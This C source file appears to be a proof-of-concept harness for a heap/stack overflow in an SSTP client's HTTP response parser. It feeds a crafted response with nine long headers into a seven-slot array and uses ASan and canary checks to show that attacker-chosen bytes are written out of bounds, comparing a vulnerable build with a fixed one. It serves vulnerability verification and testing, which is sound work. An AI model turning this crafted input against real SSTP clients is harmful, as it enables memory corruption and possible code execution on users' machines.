/* sstphttp2shell harness: calls the extractor-emitted VERBATIM sstp_http_get()
 * with a crafted first HTTP response. No protocol code is reimplemented here.
 *
 * Modes:
 *   asan      9 headers, 128-byte values, bare array[7] -> ASan OOB store
 *   safe      1 short header -> clean control
 *   plain     9 headers, 128-byte values, struct with trailing canary;
 *             prints chosen bytes written past the 7-element capacity
 *   fixed     fixed-commit function, same attack input, expect clean
 *   fixedplain fixed-commit function, canary scan, expect intact
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "shim.h"

#ifdef FIXED
#include "work/sstp-buff.c.pinned-fixed.inc"
#else
#include "work/sstp-buff.c.pinned-vuln.inc"
#endif

#define SLOTS 7
#define SLOT_BYTES ((int)sizeof(http_header_st))
#define ATK_HEADERS 9
#define VAL_LEN 128
#define SEED 0x11

static char valchar(int i, int j)
{
    return (char)('A' + ((SEED + i * 17 + j) % 26));
}

static int make_response(char *out, size_t cap, int headers, int vallen)
{
    int off = snprintf(out, cap, "HTTP/1.1 200 OK\r\n");
    for (int i = 0; i < headers; i++) {
        char name[16];
        snprintf(name, sizeof(name), "H%02d", i);
        char val[129];
        for (int j = 0; j < vallen; j++)
            val[j] = valchar(i, j);
        val[vallen] = '\0';
        off += snprintf(out + off, cap - (size_t)off, "%s: %s\r\n", name, val);
    }
    off += snprintf(out + off, cap - (size_t)off, "\r\n");
    return off;
}

static sstp_buff_st *make_buf(const char *resp, int len)
{
    sstp_buff_st *b = malloc(sizeof(*b) + (size_t)len + 1);
    b->len = len;
    b->max = len;
    b->off = 0;
    memcpy(b->data, resp, (size_t)len);
    b->data[len] = '\0';
    return b;
}

static void hex(const unsigned char *p, int n)
{
    for (int i = 0; i < n; i++)
        printf("%02x", p[i]);
    printf("\n");
}

int main(int argc, char **argv)
{
    const char *mode = argc > 1 ? argv[1] : "asan";
    int guarded = !strcmp(mode, "plain") || !strcmp(mode, "fixedplain");
    int fixed = !!strcmp(mode, "plain") && !!strcmp(mode, "asan") &&
                !!strcmp(mode, "safe");
    (void)fixed;

    int headers = (!strcmp(mode, "safe")) ? 1 : ATK_HEADERS;
    int vallen  = (!strcmp(mode, "safe")) ? 8 : VAL_LEN;

    /* Bare array for ASan detection; contiguous block for chosen-byte reads. */
    http_header_st bare[SLOTS];
    struct { http_header_st a[SLOTS]; unsigned char after[256]; } block;
    http_header_st *array = guarded ? block.a : bare;
    if (guarded)
        memset(block.after, 0xab, sizeof(block.after));
    memset(bare, 0, sizeof(bare));
    memset(block.a, 0, sizeof(block.a));

    char resp[4096];
    int rlen = make_response(resp, sizeof(resp), headers, vallen);
    sstp_buff_st *buf = make_buf(resp, rlen);
    int code = 0, count = SLOTS;

    printf("mode=%s function=%s resp_bytes=%d headers=%d value_len=%d "
           "array_slots=%d slot_bytes=%d first_oob_offset=%d\n",
           mode,
#ifdef FIXED
           "fixed-289866a4",
#else
           "vuln-1.0.20",
#endif
           rlen, headers, vallen, SLOTS, SLOT_BYTES, SLOTS * SLOT_BYTES);

    fflush(stdout);
    status_t status = sstp_http_get(buf, &code, &count, array);
    printf("status=%d code=%d count=%d\n", (int)status, code, count);

    if (guarded) {
        unsigned char *base = (unsigned char *)block.a;
        int off7 = 7 * SLOT_BYTES;
        int off8 = 8 * SLOT_BYTES;
        printf("chosen_offsets name7=%d value7=%d name8=%d value8=%d\n",
               off7, off7 + 32, off8, off8 + 32);
        printf("array7_name=");
        hex(base + off7, 8);
        printf("array7_value=");
        hex(base + off7 + 32, 40);
        printf("array8_name=");
        hex(base + off8, 8);
        printf("array8_value=");
        hex(base + off8 + 32, 40);
        unsigned char want7[8] = {'H', '0', '7', 0, 0xab, 0xab, 0xab, 0xab};
        unsigned char want7v[40];
        for (int j = 0; j < 40; j++)
            want7v[j] = (unsigned char)valchar(7, j);
        printf("chosen_match name7=%d value7=%d canary8_intact=%d\n",
               memcmp(base + off7, want7, 8) == 0,
               memcmp(base + off7 + 32, want7v, 40) == 0,
               block.after[0] == 0xab && block.after[255] == 0xab);
    }
    free(buf);
    return 0;
}
